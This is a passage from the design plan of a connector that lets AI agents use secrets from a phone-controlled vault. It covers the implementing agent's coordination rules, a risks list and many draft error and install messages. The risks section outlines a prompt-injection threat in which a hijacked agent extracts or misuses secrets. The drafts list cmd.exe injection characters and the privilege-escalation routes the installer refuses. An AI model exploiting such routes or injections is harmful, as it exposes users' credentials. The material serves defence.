   for the connector and (0.1.11, A5.4) the run helper, a **Developer ID
   Installer** certificate for the installer package, an App ID and a Developer ID provisioning profile
   that authorizes its `keychain-access-groups` entitlement (§4.2), and
   notarization credentials (a `notarytool` keychain profile), used on
   the owner's Mac (A5.3). The owner's individual Developer account;
   the team ID is passed to `scripts/sign-release`, not stored in CI.
4. **Windows**: an Authenticode code-signing certificate whose key is on
   a hardware token the owner holds (A5.3), once the business entity
   exists (owner decision, 2026-10-18).
5. **Staging**: a staging test account and the Android staging app on a
   test phone (A6); real member data is never used.
6. **GitHub**: the phase issues; branch protection on `main` with the
   three CI jobs required.

## 9. Coordination rules

1. **Scope.** The implementing agent works in `vettid-agent`. It reads
   vettid-vault, vettid-relay, vettid-android and vettid.org; it never
   pushes, comments or opens PRs there, except issues on vettid.org
   (rule 4) and the vettid-vault PRs of §7.1 when the owner assigns them.
2. **Small PRs**, one per row of §6, each with its tests passing locally
   before it is pushed; titles name the row (`A2.1: pairing`). The owner
   merges; the agent never merges.
3. **Public text** (commits, PRs, issues, code comments, this plan)
   never mentions reviews, finding ids, private
   files, local paths outside the repository, or device serials. It
   cites specifications by document and section.
4. **Spec questions go to the owner** as a vettid.org issue (title
   starting `AGENT-PLAN:`), never as an edit to a specification. Where
   the spec is silent, the agent chooses, marks it "(chosen; not in the
   spec)" in the PR, and asks.
5. **No secrets in the repository**: no keys, tokens, pairing codes,
   state files, passphrases or member data; test keys only from fixed,
   public test seeds; gitleaks in CI.
6. **Independent review before merge** for behaviour-changing fixes on
   the lock, unlock, erase and recovery paths, which here are: the state
   store and protectors (A1), wiping on `device.unlinked` and `forget`
   (AG12), pairing (A2.1) and the save-before-ack rule (A2.2). The owner
   arranges it; such fixes fail secure, retry where safe, and tell the
   operator plainly.
7. **Vectors** are stop-and-report items; never edited or skipped.
8. **Machine load**: one heavy command at a time; `go test -p 1` for
   integration packages and `-p 2` at most otherwise; one dev stack at a
   time, torn down when done; no parallel test runs from several agents
   on one machine.
9. **Commit trailers and PR bodies**: as the harness provides them; no
   other attribution.

## 10. Risks

1. **Prompt injection reads secrets into an agent's context.** Pattern 1
   (`item.get`) hands the value to the agent by design, and its app may
   keep it in its history. Mitigation: AG13: reveal off for each item
   until the member turns it on, three ways that keep the value from the
   agent, sent once when revealed; `ask` defaults, per-item inclusion,
   rate limits and suspension in the vault; tool texts give AG13's order;
   values never cached. A hijacked agent can still misuse a run (the
   command it asks for) or a proxy (the API calls it makes): the phone
   shows the command and the host, and items can bind programs (§4.9).
2. **Dependency on vettid-vault's code.** A change in the client or the
   wire packages lands in the connector at the next pin update.
   Mitigation: pinned commits, vectors (§5), update PRs with the
   dev-stack tests.
3. **Weak binding in headless mode.** The passphrase protector is not
   machine-bound (§4.2). Mitigation: said in `status` and the docs;
   TPM where present.
4. **Malware running as the operator.** It could read the state file
   with the operator's rights (where no hardware protector binds it) or
   start the connector itself. Mitigation: no listener of any kind, so
   only a process that starts the connector reaches its tools; the TPM,
   Keychain or DPAPI protector; and the vault, not the connector,
   enforces grants, limits and approvals.
5. **Vault locked or held.** Agents stall; status statements lapse
   (fail closed, as designed). Mitigation: clear tool errors (§11).
6. **Long-offline connectors** need re-pairing (§4.6, Q4).
7. **Unsigned or unknown binaries blocked** on Windows (Smart App
   Control) and macOS (Gatekeeper). Mitigation: AG4 signing before
   those platforms are offered.
8. **MCP churn.** Transports and client behaviour change. Mitigation:
   the MCP layer is one package with golden files.
9. **Member attention.** Session requests and referrals are prompts on
   the phone. Mitigation: the vault's referral cap and its bound on session prompts (Q3, AV6); AG8's bound.

## 11. Draft texts

Connector (terminal and MCP tool errors):

- **Pairing, start** (0.1.22, **NEW**, replacing "Paste the pairing
  code…"): "Type the pairing code from Devices & agents on your phone,
  or paste its link. The code expires 10 minutes after the phone
  showed it."
- **Code refused before sending** (0.1.22, the enrollment text,
  ENROLLMENT-CODES §3.1, in its case): "codes never contain 0, 1, I, L
  or O"
- **Code didn't work** (0.1.22, **NEW**; every failure of a short
  code): "That code didn't work. Check it, or choose Show a link
  instead on your phone and paste the link here."
- **Clock may be wrong** (0.1.22, **NEW**; the relay's salt list fails
  the clock check of VAULT-MESSAGING §6.7.2): "Couldn't check the code:
  this computer's clock may be wrong. Check it, or choose Show a link
  instead on your phone and paste the link here."
- **Relay not reached** (0.1.22, **NEW**; a `429`, a `5xx` or a network
  error at the redeem): "Couldn't reach the relay. Try again, or get a
  new code on your phone."
- **Not enough memory** (0.1.22, **NEW**): "This computer doesn't have
  the 256 MB of free memory needed to check the code. Close something
  and try again." (The desktop's texts for the short code live in
  vettid-desktop, for the owner's approval there, and say the same as
  these five NEW texts.)
- **SAS**: "Check that your phone shows the same code: 123 456. Approve
  on your phone only if it matches."
- **Waiting**: "Waiting for you to approve on your phone…"
- **Paired**: "Paired with your vault. Your phone decides what this
  agent may do."
- **Rejected** (§6.7): "Rejected on your phone."
- **Expired**: "The pairing timed out. Start again from your phone."
- **Access requested** (AG8): "This agent needs access to your vault.
  Allow it on your phone, then try again."
- **Access denied**: "Access was declined on your phone."
- **Waiting for approval** (AG9): "Waiting for your approval on your
  phone. Check again with leash.check_status."
- **Approval window passed** (AG9; `pending` with
  `waiting_for_approval` false): "The time to approve this request on
  your phone has passed; waiting for your vault's final answer. Check
  again with leash.check_status."
- **Superseded** (`superseded`): "Another copy of this request took its
  place, so its answer cannot be returned here. Make the request again
  if you still need it."
- **Denied** (`denied`): "Declined on your phone."
- **Not allowed** (`forbidden`): "Your vault does not allow this agent
  to do that. You can change its permissions on your phone."
- **Vault locked or unreachable**: "Your vault did not answer. It may be
  locked; unlock it on your phone."
- **Daily check** (`owner_check_required`): "Your vault is waiting for
  your daily check. Open VettID on your phone."
- **Suspended**: "Your vault paused this agent after repeated refused
  requests. You can resume it on your phone."
- **Unlinked** (AG12): "This agent was removed from your vault. Its
  keys have been deleted from this computer."
- **Refused by the relay** (AG12): "Your vault's relay refused this
  agent. If you removed it on your phone, run `vettid-agent forget`."
- **Not machine-bound** (`status`, passphrase protector): "Keys are
  protected by your passphrase only, not bound to this computer."
- **Access ended** (AG8; `access_denied` during the quiet period after a
  session the member ended): "Access was ended on your phone. No new
  request is sent before 15:04." (the time as the code writes it,
  `15:04` in local time)
- **Bound to this computer** (`pair`): "Keys are bound to this
  computer: <reason>.", for DPAPI "Keys are bound to this computer:
  Windows DPAPI, for this Windows user."
- **Domain account** (`pair` with DPAPI, `status`): "This Windows
  account is a domain account: your organization can recover keys
  protected for it."
- **Roaming profile** (`pair` with DPAPI, `status`): "This Windows
  account has a roaming profile: keys protected for it also open on the
  other computers where your profile is loaded."

Ways to use a secret (AG13; new drafts):

- **README note** (A3.6, done in vettid-agent #36, as merged):
  "**Shared values may stay on disk.** `leash.request_secret` hands an
  item's values to the agent's app. Many apps keep tool results in
  their chat history or logs on disk, so a value may stay there after
  the task. The connector wipes only its own copies. Share with an
  agent only the items you accept being stored that way. Safer ways for
  an agent to use a secret are planned."
- **Way not allowed** (`way_not_allowed`): "Your vault does not allow
  this agent to use that item this way. It allows: <ways>. You can
  change this on your phone."
- **Program not allowed** (`program_not_allowed`): "This item may be
  used only with the programs you allowed on your phone."
- **Program not found** (`program_not_found`): "The program was not
  found or cannot be run. Give an absolute path, or a name found in the
  connector's search path."
- **Run failed** (`run_failed`): "The program could not be started."
- **Too many proxies** (`proxy_limit`): "Too many proxies are open.
  Close one with leash.close_proxy and try again."
- **No such proxy** (`proxy_not_found`): "No proxy with that address is
  open. It may have ended; open a new one with leash.open_proxy."

Erratum of 2026-11-05 (0.1.10): connector texts for the owner's
approval, each marked NEW except where the owner already chose it:

- **Old vault** (`vault_too_old`; owner decision of 2026-11-05, option
  a, as chosen): "Your vault is too old for this connector. Update your
  vault, then try again."
- **Variables not allowed** (`env_not_allowed`), NEW: "Your vault does
  not let this program receive these variables: <names>. You can allow
  them for this program on your phone."
- **Batch file argument** (`argument_not_allowed`, 0.1.15, replacing
  "Batch file"; as in vettid-agent #51), NEW, followed by a detail in
  parentheses that names the part and the kind of character or its code
  point, never an argument's value (for example "(argument 2 holds
  &)"): "This program is a Windows batch file (.cmd or .bat), which
  runs through cmd.exe. Its arguments and the environment variables the
  request sets can't hold any of % & | < > ^ ( ) ! " or a control
  character, or any character outside ASCII, and can't end in a
  backslash. Its path, its working folder and the folders from your
  account it is given (such as APPDATA) can't hold those ASCII
  characters or a control character, and none of the folders it gets,
  the PATH it searches included, can hold a character this system turns
  into one of them or into a slash, backslash or colon (such as a
  full-width quotation mark). A variable can't be named as one cmd.exe
  sets itself, such as CD or ERRORLEVEL. Pass a value in a file
  instead, or move the program to another folder."
- **Secret not for a batch file** (`argument_not_allowed`, 0.1.15),
  NEW: "This program is a Windows batch file (.cmd or .bat), and the
  secret's value can't be given to it in an environment variable:
  cmd.exe would read some of its characters as commands. Give it to
  this program as a file (how: file) instead."
- **Answer lost** (`withheld`, 0.1.15, vettid-agent #48), NEW: "Your
  vault handled this request, but its answer with the value was lost
  on the way, and asking again went the same way. Make the request
  again."
- **Program moved** (`program_not_found`, the path changed before the
  start), NEW: "The program changed while it was being started, so it
  was not run. Try again."
- **Not a plain local path** (`program_not_found`), NEW: "The program's
  path goes through a link, a network share, a removable drive or a
  file stream, so it cannot be run with a secret. Give the program's
  own path on a local drive."
- **Not a program** (`program_not_found`: not a regular file, or on
  Windows an extension other than .exe, .com, .cmd or .bat), NEW: "This
  is not a program that can be run with a secret. Give the path of a
  program file (on Windows, an .exe, .com, .cmd or .bat file)."
- **Script** (`program_not_found`), NEW: "This program is a script, so
  it cannot be run with a secret directly. Run its interpreter with the
  script as an argument instead."
- **Two programs running** (`rate_limited_local`, a third run), NEW:
  "Two programs are already running with secrets. Wait for one to
  finish, then try again." (0.1.16: not used while a slot is out of use;
  see "A run slot out of use".)
- **Changeable program, separate-account mode** (`program_not_found`,
  0.1.16, GC #15787), NEW: "This program, or a folder it is in, can be
  changed by an account other than an administrator's, so it can't be
  run with a secret here, even approved. Install it where only an
  administrator can change it."
- **Changeable program, no pin yet** (`program_not_found`), NEW: "This
  program, or a folder it is in, can be changed by the user this
  connector runs as, and your phone has not approved it yet. Install
  it where only an administrator can change it, or approve it once
  from such a place."
- **Approval screens** (the Android app, AA8; drafts for ANDROID-PLAN),
  NEW:
  - `program_unrecorded`: "First run of this program with this item.
    Fingerprint: <fp>. If you approve, later runs of this exact file
    may run without asking, as this item's settings allow."
  - `program_changed`, same path: "This program has changed since you
    approved it. Before: <old fp>. Now: <fp>. If you did not update
    it, deny."
  - (0.1.47, draft) for a git entry, the sentence "If you approve,
    later runs of this exact file may run without asking, as this
    item's settings allow." is replaced by "Git commands ask each time,
    except the fetches and pushes you've approved." (VAULT-MESSAGING
    0.101.0 "Git transfers"; a transfer's own lines follow it there):
    `program_unrecorded`: "First run of this program with this item.
    Fingerprint: <fp>. Git commands ask each time, except the fetches
    and pushes you've approved."; `program_changed`: "This program has
    changed since you approved it. Before: <old fp>. Now: <fp>. If you
    did not update it, deny. Git commands ask each time, except the
    fetches and pushes you've approved."
  - `program_changed`, another path: "This program moved to <path>. It
    was approved at <old path>. Before: <old fp>. Now: <fp>. If you did
    not move or update it, deny."
- **Memory file refused** (`run_failed`, Linux), NEW: "This computer does
  not allow the connector to run the program from its sealed copy, so
  it was not run."
- **File in use** (`program_not_found`, Windows: open for writing
  elsewhere), NEW: "The program is being changed by another program,
  so it was not run. Try again when it is finished."
- **Copy failed** (`run_failed`, macOS: the private copy could not be
  made or started), NEW: "The program could not be copied to run it
  safely, so it was not run."
- **`--run-path`, bad value** (startup), NEW: "--run-path <dir>: give
  an absolute path to an existing directory."
- **`--run-path`, too many** (startup), NEW: "--run-path: at most 16
  directories."
- **`--run-path`, changeable** (startup; owner decision of 2026-11-05,
  option a), NEW: "--run-path <dir>: this folder, or a folder above
  it, can be changed by the user this connector runs as. Use a folder
  only an administrator can change."
- **`--run-path`, a link** (startup), NEW: "--run-path <dir>: this
  folder is a link, junction or other reparse point (a OneDrive folder,
  for example). Use a plain local folder."
- **Separate account required** (`separate_account_required`, 0.1.16, AG14), NEW. Where the mode exists (Windows after A5.5, Linux after A5.6, macOS after A5.4): "Running programs and opening proxies with a secret need the connector installed in its own account. Ask your administrator to run `vettid-agent install`, then try again." Elsewhere: "Running programs and opening proxies with a secret are not available on this system yet."
- **Working folder not allowed or not shared** (`cwd_not_allowed` with `where: cwd`, 0.1.17, GC #15810; the vault's code, and the connector's for a folder not shared on this computer or outside the approved entry; (0.1.46) on Windows, for a run in a member folder: `cwd` in none of the item's entries or in no finished share, or a final path outside the entry or the share in more than case, §4.9), NEW: "That folder is not shared with the connector for this item. Share it on your phone and with `vettid-agent share`." (AGENT-SEPARATE-ACCOUNT §8).
- **Input or output not allowed** (`cwd_not_allowed` with `where: input` or `output`, 0.1.17), NEW, with no mention of `share`: "That file or folder is not in the folders you allowed for this item. Add its folder on your phone (with changes allowed for a folder to save files into), then try again."
- **Read-only folder, share writable** (`cwd_not_allowed` with `where: cwd`, from the service, 0.1.17, GC #15855; (0.1.46) also when the program's token may write or delete in the folder itself, whatever granted it, §4.9; <folder> is the item's entry and <shared folder> the share's folder: the same, one above it or one inside it), NEW, naming the folder and both ways out, never a value: "<folder> is read only for this item, but <shared folder> is shared with write access on this computer. Ask your administrator to share it read only (`vettid-agent share --name <n> <shared folder>`, without `--write`), or allow changes to <folder> for this item on your phone."
- **Folder check failed** (`run_failed`, a run in a member folder on Windows whose catalog did not come in time, or whose answer from the vault names no folder that holds `cwd`, 0.1.46), NEW: "Your vault did not give the connector what it needs to check the folder, so nothing was run. Try again."
- **Shared folders not readable** (`run_failed`, a run in a member folder on Windows, the service's record of shared folders can't be read or contradicts itself, 0.1.46), NEW: "The connector could not verify its list of shared folders on this computer, so nothing was run. Ask your administrator to run `vettid-agent status`."
- **Folder not openable** (`run_failed`, a run in a member folder on Windows, shared, that the launcher can't open as the runner or whose path it refuses: a link or a short name in it, not a folder, or a final path that can't be read, 0.1.46), NEW: "That folder could not be opened or checked on this computer, so nothing was run. Check that it exists, that its path is the real one with no link or short name in it, and that no other program is using it. If all that is right, ask your administrator to share it again."
- **Folder name differs in capitals** (`cwd_not_allowed` with `where: cwd`, a run in a member folder on Windows whose path differs from the shared folder's, or whose final path from the item's entry or the shared folder, only in case, 0.1.46), NEW: "The folder's name on this computer differs in capitals from the one you listed or shared, so nothing was run. List it on your phone exactly as the computer shows it. If it was renamed, ask your administrator to share it again."
- **Old vault, folders and files** (`vault_too_old` for a run with `inputs`, `output` or a `cwd` outside `work/` against an item whose catalog entry has no `folders`, 0.1.17; (0.1.46) or whose `item.run` answer has none, §4.9), NEW: "Your vault's software can't run programs in your folders or hand files in and out yet. Update your vault, or run without a folder."
- **README, folders** (0.1.17, GC #15855), NEW, added to the README's section on running commands: "A program run for an item can reach every folder that is shared with this computer's pairing, not only the folders listed for that item. The item's list decides where a run may start and where files are copied. Share only folders you are willing for every item of this pairing to reach. On Windows, install with a standard account, not an administrator: the installer refuses when UAC is off or the account is the built-in Administrator, and warns when the account is in Administrators."
- **Administrator member, install stops, Linux** (`vettid-agent install` on Linux, 0.1.20, GC #16214 a, #16258 a, #16331 a-a; AGENT-LINUX-RUNTIME §11), NEW, one of four by the result. When the account can become an administrator with no password: "<user> can become an administrator on this computer without typing a password (<reason>). The connector's own account protects its keys only from programs that can't, so it cannot be installed for this one. Remove that, or ask your administrator to, or make a standard account for the agent, and run this again." <reason> is one of: "a sudo rule that asks for no password", "a sudo setting that skips the password", "sudo doesn't ask again for more than a day", "a doas rule that asks for no password", "a login setting that skips the password", "a polkit rule that lets it <action id> without a password", "its password is empty", "the password of <account> is empty", "membership of the <group> group", "access to <service>, which runs as an administrator", "it can change <file>, which decides who is an administrator", "<file> on this computer lets every account do <action> without a password". When the account can read or type what the keys or the password pass through: "<user> is in the <group> group, which can <read or type every keystroke, the administrator's password included | read the password hashes | read the computer's memory>. The connector's own account cannot protect its keys from it, so it cannot be installed for this one. Remove <user> from that group (it then signs out and in again), or make a standard account for the agent, and run this again." For the stock grants the rules file covers (Fedora's package installs and firewall, Ubuntu's printer setup): "<user> can <install or remove signed software and change the firewall | add a printer from any file or change the print server's settings> on this computer without typing a password, and <software's install scripts run | the printer setup reads that file> as an administrator. Make those actions ask for the password by running, in a terminal where no agent runs, /usr/bin/sudo /usr/local/libexec/vettid-agent/vettid-agent rules-file --write (it writes <path>; run it without --write to read the file first), then run this again." When a check could not be made: "The connector could not check <what> for <user>. It installs only for an account it has checked. <What to fix>, and run this again." At a run start or a proxy's opening, a check that could not be made: "The connector could not check <what> just now, so this was refused. Try again in a minute." For a program polkit lets every account run as an administrator: "<user> can run <program> as an administrator without typing a password" (the reason names the program; there is no rule to name). <what> and <what to fix> name the file, the setting, the module, the program or the service, never its contents.
- **Administrator member, Linux** (`member_is_admin`, the stub, any tool, on Linux, 0.1.20, GC #16214 a), NEW: "Your account can become an administrator on this computer without typing a password (<reason>), so the connector in its own account can't keep its keys from your programs. Remove that, or ask your administrator to, and then run, in a terminal where no agent runs: /usr/bin/sudo /usr/local/libexec/vettid-agent/vettid-agent status --name <n>. Or use a standard account for the agent, or the connector in your own account, as the README says (it can use secrets, but not run programs or open proxies)." For a group, the Fedora package grant and a check not made, the first sentence is the matching one from the install texts, in the second person; after leaving a group: "sign out and in again first".
- **Status, administrator check, Linux** (the member's `vettid-agent status` on Linux, 0.1.20), NEW. For a member who can use sudo with a password: "Programs you run can't run programs as an administrator unless your password is typed. After you use sudo in a terminal, sudo doesn't ask again in that terminal for <minutes> minutes, so programs there can; and a program already running in your account can capture your password when you type it. Checked <time>." For a member who can't use sudo: "Your account can't become an administrator without an administrator's password, so programs you run aren't given a way to reach the connector's keys. Checked <time>." Then one line per reported setting: "sudo doesn't ask again in any terminal once you've typed your password" / "sudo doesn't ask again for <minutes> minutes" / "doas doesn't ask again for a while" / "polkit doesn't ask again for a few minutes" / "Your account can read the system logs: a program a run starts must not write a secret to them" / "Your account can read the screen on some computers" / "Your account can write to other terminals" / "polkit lets your account <action> without a password".
- **README, sudo password** (0.1.20, GC #16214 a), NEW, added to the README's section on running commands on Linux: "On Linux the connector's keys are protected by your password: programs you run can't run programs as an administrator unless it is typed. That protection has limits. For a few minutes after you use sudo in a terminal, sudo doesn't ask again there, so programs in that terminal can become an administrator. A program already running in your account can show a password prompt of its own, read what you type, or have changed your shell's start-up files earlier, and so capture your password. Run the commands above that start with /usr/bin/sudo in a terminal where no agent runs, preferably a new one after signing in again, and type your password only into a command you started yourself. If your account can become an administrator without typing a password (a sudo rule that asks for none, an empty password, or membership of a group such as docker), the connector refuses to run programs or open proxies for it, and says why. On Fedora, the stock settings let your account install software and change the firewall without a password, and on Ubuntu desktops, add a printer from any file or change the print server's settings; make those ask for the password with /usr/bin/sudo /usr/local/libexec/vettid-agent/vettid-agent rules-file --write (which writes <path>; without --write it prints the file), then install again. The rules file changes the answer for every user on the computer, not only for you: installing or removing software, changing the firewall, and setting up printers then ask for an administrator's password. Arch and other distributions without dpkg or rpm are not supported. The account can read the system logs if it is in adm or systemd-journal (Ubuntu's first user is): a program you let a run start must not write a secret to them. On Ubuntu Server the first user is also in lxd, which counts as an administrator: use another account for the agent there."
- **Administrator member, install stops** (`vettid-agent install` on Windows, 0.1.17, GC #15862 a), NEW: "<user> is an administrator on this computer. The connector's own account protects its keys only from a standard account, so it cannot be installed for this one. Make a standard account for daily use and the agent, and run this again naming it." With UAC off: "User Account Control is off on this computer, so every program runs with full rights and the connector cannot protect its keys. Turn it on and run this again." For the built-in Administrator the first text is used.
- **The member checks, install stops, Windows** (`vettid-agent install`, 0.1.31, the texts vettid/vettid-agent#106 and #107 built; A5.5), NEW, approved by the owner (0.1.32, GC #27519), one by the refusal. (0.1.51, approved by the owner, GC #35507 and #35680; in place of the one text for domain and work accounts, GC #27162 a) An Entra ID account: "<user> is a work account (Entra ID). The connector can't yet check whether such an account is an administrator on this computer, so it cannot be installed for this one. Make a local standard account for the agent, and run this again naming it." A domain account, no domain controller reached (Windows errors 1311, 1355 and 1908): "<user> is a domain account. To check that it is not an administrator here, the connector asks the domain for the account's groups and rights, and no domain controller could be reached (<reason>). It installs only for an account it has checked. Connect this computer to the domain's network, and run this again; or make a local standard account for the agent and name it." A domain account, any other error: "<user> is a domain account. To check that it is not an administrator here, the connector asks the domain for the account's groups and rights, and Windows refused (<reason>). It installs only for an account it has checked. A domain administrator can check that the account is enabled, not locked out or expired, and allowed to access this computer from the network; then run this again. Or make a local standard account for the agent and name it." <reason> says it in words for 1385 (the account may not access this computer from the network), 1331 (disabled), 1909 (locked out), 1793 (expired), 1328 (outside its logon hours) and 1317 (unknown to the domain), otherwise Windows' message and its code. A refused privilege: "<user> holds a right on this computer that lets a program read or replace other accounts' files (<right>). The connector cannot protect its keys from such an account. Name a standard account with no such right, and run this again." A service account in Administrators: "Administrators on this computer holds a service account (<entry>), so a program running as that service has every administrator's rights. The connector refuses to install while it is there. Remove it from Administrators, and run this again." A domain controller: "This computer is a domain controller, which has no accounts of its own, so the connector can't be installed on it for a local standard account. Install it on a workstation or a member server." Not a user account: "<user> is not a user account on this computer. Name the standard account the agent runs in, and run this again." The installer's token not fully elevated (0.1.32, as built): "This must run with an administrator's full rights, given at a User Account Control prompt: in an administrator account, open a prompt with "Run as administrator" and run this there. SYSTEM never gets its rights through that prompt, nor, unless Admin Approval Mode is turned on for it, does the built-in Administrator: use another administrator account. If User Account Control was turned on recently, restart the computer first." A check not made: "The connector could not check <user>'s account (<what>). It installs only for an account it has checked. Run this again; if it keeps failing, check that the account exists on this computer." <right>, <entry> and <what> name the privilege, the account or the check, never a secret (they can carry a SID, a registry value or a Windows error). (0.1.52, card GC #35704) A member of Hyper-V Administrators or docker-users, at an install: "<user> is in the group <group> on this computer (<how>). Its members can take over the computer, even though they are not administrators, so the connector could not protect its keys from this account. It was not installed. An administrator can remove <what> from <group>. Then sign <user> out and in again, and run this again. Or make a standard account for the agent, and run this again naming it." <how> is one of: "directly"; "through <a group>"; "through one of its groups"; "through <a group>, which every account is in", ", which an account's scheduled tasks run in", ", which an account's services run in", ", which every service runs in" or ", which any account may be in"; (0.1.53) ", which every local account is in", ", which this computer's own administrators are in" or ", which an account is in after some kinds of sign-in" (REMOTE INTERACTIVE LOGON and the like); for LOCAL and INTERACTIVE ", which an account signed in at this computer is in", and Users has ", which any account may be in"; "through a group that accounts are in by how they sign in or run"; "through a group every account is in". <what> is the account or the group in <how>; where <how> names neither, the sentence is "An administrator can find the group through which <user> is in <group>, and remove it from <group>." **At an upgrade or a repair** no text asks for another account to be named; <done> is "upgraded" or "repaired". The two groups: as above, with "The pairing was not <done>." for "It was not installed." and without the last sentence. An administrator: "<user> is an administrator on this computer. The connector's own account protects its keys only from a standard account, so the pairing was not <done>. Make <user> a standard account again, then sign <user> out and in again, and run this again." A refused privilege: "<user> holds a right on this computer that lets a program read or replace other accounts' files (<right>). The connector cannot protect its keys from such an account, so the pairing was not <done>. An administrator can take that right away; then sign <user> out and in again, and run this again." An Entra ID account: "<user> is a work account (Entra ID). The connector can't yet check whether such an account is an administrator on this computer, so the pairing was not <done>. To use the connector on this computer, uninstall it and install it again for a standard local account." A domain account: the two texts above, with "so the pairing was not <done>." in place of "It installs only for an account it has checked." and without naming a local account. A check not made: "The connector could not check <user>'s account (<what>), so the pairing was not <done>. Run this again; if it keeps failing, check that the account exists on this computer." Not a user account (only for a SID of this computer, or one that is known not to be a user): "<user> is not a user account on this computer, so the pairing was not <done>. Check that the account the connector was installed for is still there, and run this again." Every other refusal keeps the install's text there. (0.1.53, card GC #35831) **Administrators holds a group many accounts are in**, at every act: "The group Administrators on this computer holds <group>, <why>. So every program <user> runs could get an administrator's rights, and the connector could not protect its keys. <result> An administrator can remove <group> from Administrators. Then sign <user> out and in again, and run this again." <why> is the phrase in <how> above; <result> is "It was not installed.", "The pairing was not upgraded." or "The pairing was not repaired." **A Microsoft account's SID** that may be the member's own. In Administrators or one of the two groups: "The group <group> on this computer holds <SID>, a Microsoft account that may be <user>'s own. If it is, every program <user> runs could <can>, and the connector could not protect its keys. <result> <way out>" <can> is "get an administrator's rights" for Administrators and "take over the computer" for the two groups. With a refused privilege: "A Microsoft account that may be <user>'s own, <SID>, holds a right on this computer that lets a program read or replace other accounts' files (<right>). If it is <user>'s, the connector could not protect its keys. <result> <way out>" (<right> ends with ", through <group>" where a local group has it; from the check service, which passes neither on, ", through one of this computer's groups", without the SID, and "it can be taken out of that group"). <way out>: "An administrator can check whose it is. If it is <user>'s, <change>; then sign <user> out and in again, and run this again." and, at an install: "Otherwise make a local standard account that isn't linked to a Microsoft account, and run this again naming it.", at an upgrade or a repair: "Otherwise uninstall the connector, and install it for a local standard account that isn't linked to a Microsoft account." <change> is "it can be taken out of <group>" or "the right can be taken away". With no domain controller reached, <reason> carries the status alone, never a substatus such as "disabled", also where the whole error is shown. Shown before an upgrade asks for a domain controller: "Looking for a domain controller of <domain>…"
- **Pairing refused, elevation proves nothing, Windows** (`pair` or `forget` refused `not_allowed` for `elevation_unproven`, or `pair` refused `member_is_admin`, 0.1.31; A5.5), NEW, approved by the owner (0.1.32, GC #27519). `not_allowed` on `pair` or `forget` (a client that is not elevated, or `elevation_unproven`; the client learns only `not_allowed`), as built before #110: "This needs an administrator: start it as an administrator, as the README says." `member_is_admin` on `pair`: "This account is the pairing's member and an administrator on this computer, so the connector service refuses to pair from it: its programs can get an administrator's rights without asking. Ask another administrator of this computer to run it, or take this account out of Administrators."
- **The install, Windows** (`vettid-agent install`, 0.1.32, as vettid/vettid-agent#110 built; A5.5), NEW, approved by the owner (GC #27519). The confirmation: "The connector for pairing <n> will be installed for the account <user> (<SID>)." then "Is this the account the agent runs in? Install it? [y/N]"; on no: "Nothing was installed." A name that is not a pairing's: ""<n>" is not a pairing's name: use 1 to 32 lowercase letters, digits or hyphens, starting with a letter or digit, and not a Windows device name." Done (message bodies; refusals carry the command's prefix, and the prompt's spacing and `--yes` are aside): "Installed the service <service>, the program in <folder> and the configuration <file>.", then, without the launcher beside the program, "The launcher was not beside this program, so it was not copied: runs need it.", then "Next, pair it, from a prompt opened with "Run as administrator":" and the command `"<program>" pair --name <n> <pairing code>`. The usage text is not recorded here; part 4 changes it, since the install then starts the service. A name in use or with leftovers: "A connector of this name is already installed on this computer (<what>). Choose another name, or remove that one first." A shared folder others can change: "The connector's shared folder can be changed by an account that is not an administrator (<what>). The connector doesn't install into it or take it over. An administrator should check who made it, remove it, and run this again." Only for a folder found unsafe (its owner, access or type); as built, an error opening or reading the folder or its access list gets it too, and from part 4 gets the next text (codex's Medium on #110). A failed step: "The connector could not be installed (<what>). Run this again; if it keeps failing, the reason in parentheses says which step failed." ("the reason above" as built; part 4 changes it.) <what> names the step, path or object, never a secret.
- **Runs held after a failed hand-over, Windows** (`vettid-agent install`, A5.5 part 4, 0.1.32, the lead's call GC #27521), NEW, approved by the owner (0.1.33, GC #27726, as vettid/vettid-agent#111 built), each with exit 1 and the install kept. Held: "The connector is installed, but it can't run programs yet: its run accounts' passwords could not be handed to its service (<what>). Runs stay held until they are; this release can't hand them over again." (0.1.36: from vettid/vettid-agent#114 the way out is `install --upgrade`, which gives a new pair; the text should say so, 7b xi) Unknown: "The connector is installed, but whether its run accounts' passwords reached its service is not known (<what>). Runs work only if they did." After either, before the pair line: "To see whether runs are held, from a prompt opened with "Run as administrator":" and `"<program>" status --name <n>`, then "It says "no runner passwords are stored yet" while they are." A lost or uncertain answer found stored when asked again (a note; the install succeeds): "The service's answer to the hand-over was lost or uncertain (<what>); asked again, it holds the run accounts' passwords." <what> names the step and its error (a Windows or pipe error), never a secret.
- **The install's run accounts and a service left running, Windows** (`vettid-agent install`, A5.5 part 4, 0.1.33, as vettid/vettid-agent#111 built), NEW, approved by the owner (0.1.34, GC #27770). After "Installed the service …": "Made the run accounts <slot 1> and <slot 2>." A note when the service could not be stopped after the hand-over: "The service could not be stopped after the hand-over (<what>); it stops itself when idle, and what was stored takes effect when it next starts."
- **Scheduled tasks, Windows** (A5.5 part 5, 0.1.34, as vettid/vettid-agent#112 built), NEW, approved by the owner (GC #27864). A kept install (its service could not be confirmed stopped): "The connector could not be installed, and what it made is kept, since its service could not be confirmed stopped (<what>). Installing it again is refused while those are there; an administrator removes what the reason in parentheses names." <what> names the failed step and each step left, among them each run account's deny entries, with its SID, on both Tasks folders and the items under them. The elevated `status`: "Run account <name> (slot <n>) is not as installed: it is not denied scheduled tasks (<what>)." A held service: "runs are held: a run was refused because a run account is not denied scheduled tasks (<what>); runs stay held until an administrator removes this pairing and installs it again" (0.1.36: now ends "... until an administrator runs vettid-agent install --upgrade --name <n>, which restores the entries, or removes this pairing and installs it again"; see Upgrade, Windows). The member's text for a run refused at `task_deny` is owed.
